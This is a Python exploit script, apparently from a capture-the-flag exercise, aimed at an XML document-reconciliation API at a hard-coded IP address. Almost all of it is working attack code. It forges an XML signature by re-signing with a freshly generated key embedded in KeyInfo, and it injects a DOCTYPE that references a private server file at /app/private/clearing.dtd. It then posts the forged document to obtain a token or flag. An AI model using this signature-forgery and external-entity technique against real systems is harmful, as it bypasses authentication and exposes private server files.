#!/usr/bin/env python3
"""ALT-011: exactly 1 GET + max 2 POST reconcile on CTF target. Never commit.
Fresh local RSA private key only in process memory; send public KeyInfo.
No raw XML, private keys, signed response, tokens, or flags in public logs.
"""
import base64,hashlib,json,time,urllib.request,urllib.error
from lxml import etree
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding,rsa
BASE="http://89.108.127.99:8097"
NS={'ds':'http://www.w3.org/2000/09/xmldsig#'}
DS='{'+NS['ds']+'}'
def canon(el):return etree.tostring(el,method='c14n',exclusive=True,with_comments=False)
def make(source):
    root=etree.fromstring(source,etree.XMLParser(load_dtd=False,resolve_entities=False,no_network=True))
    sig=root.xpath('.//ds:Signature',namespaces=NS)
    ref=root.xpath('.//ds:Signature/ds:SignedInfo/ds:Reference',namespaces=NS)
    if len(sig)!=1 or len(ref)!=1 or not ref[0].get('URI','').startswith('#'):
        raise ValueError('Unexpected public XMLDSig')
    ident=ref[0].get('URI')[1:]
    selected=root.xpath('//*[@Id=$ident]',ident=ident)
    if len(selected)!=1:raise ValueError('Signed Id not unique')
    digest=base64.b64encode(hashlib.sha256(canon(selected[0])).digest()).decode()
    if digest!=ref[0].find(DS+'DigestValue').text:raise ValueError('Reference digest mismatch before test')
    info=sig[0].find(DS+'SignedInfo')
    value=sig[0].find(DS+'SignatureValue')
    if info is None or value is None:raise ValueError('SignedInfo / SignatureValue absent')
    key=rsa.generate_private_key(public_exponent=65537,key_size=2048)
    signed=canon(info)
    raw_sig=key.sign(signed,padding.PKCS1v15(),hashes.SHA256())
    key.public_key().verify(raw_sig,signed,padding.PKCS1v15(),hashes.SHA256())
    value.text=base64.b64encode(raw_sig).decode()
    pub=key.public_key().public_numbers()
    ki=etree.SubElement(sig[0],DS+'KeyInfo')
    rs=etree.SubElement(etree.SubElement(ki,DS+'KeyValue'),DS+'RSAKeyValue')
    for name,num in (('Modulus',pub.n),('Exponent',pub.e)):
        etree.SubElement(rs,DS+name).text=base64.b64encode(num.to_bytes((num.bit_length()+7)//8,'big')).decode()
    doc=etree.tostring(root,encoding='UTF-8',xml_declaration=True)
    doctype=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
    doc=doc.replace(b'?>\n',b'?>\n'+doctype+b'\n',1)
    reparsed=etree.fromstring(doc,etree.XMLParser(load_dtd=False,resolve_entities=False,no_network=True))
    newinfo=reparsed.xpath('.//ds:Signature/ds:SignedInfo',namespaces=NS)[0]
    newval=base64.b64decode(reparsed.xpath('.//ds:SignatureValue/text()',namespaces=NS)[0])
    key.public_key().verify(newval,canon(newinfo),padding.PKCS1v15(),hashes.SHA256())
    if doc.count(b'<m:Narrative>&footer;</m:Narrative>')!=1:
        raise ValueError('Narrative entity not preserved')
    return doc
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}))
def request(path,body=None):
    req=urllib.request.Request(BASE+path,data=body,
      method='POST' if body is not None else 'GET',
      headers={'User-Agent':'Meridian-CTF-ALT011/1.0','Accept':'application/json,application/xml',
               **({'Content-Type':'application/xml'} if body is not None else {})})
    try:
        with OP.open(req,timeout=12) as res:return res.status,res.read(50000)
    except urllib.error.HTTPError as ex:return ex.code,ex.read(50000)
def brief(status,body):
    try:obj=json.loads(body)
    except ValueError:obj={}
    if not isinstance(obj,dict):obj={}
    detail=str(obj.get('detail',''))
    allowed={'Historic authorization reference missing','Signature verification failed',
             'Reference digest mismatch','Invalid signature container','Unsupported reference count',
             'Signature reference is ambiguous'}
    result={'status':status,'known_detail':detail if detail in allowed else 'other',
            'token_returned':bool(obj.get('reconciliation_token')),
            'flag_like':b'CTF365{' in body}
    if result['token_returned'] or result['flag_like']:
        from meridian_alt07_git_metadata import seal
        result['private_encrypted_response_chunks']=seal(body.decode('utf8','replace'))
    return result
def main():
    status,original=request('/api/documents/CLR-2610-071.xml')
    print('ALT011 original GET',status,len(original))
    if status!=200:return
    altered=make(original)
    print('ALT011 offline canonical signature and digest checked, altered bytes:',len(altered))
    time.sleep(2.4)
    code,raw=request('/api/imports/reconcile',original)
    baseline=brief(code,raw)
    print('ALT011 baseline:',json.dumps(baseline))
    if code==429 or baseline['token_returned'] or baseline['flag_like']:return
    time.sleep(2.4)
    code,raw=request('/api/imports/reconcile',altered)
    print('ALT011 self-signed KeyInfo:',json.dumps(brief(code,raw)))
if __name__=='__main__':main()
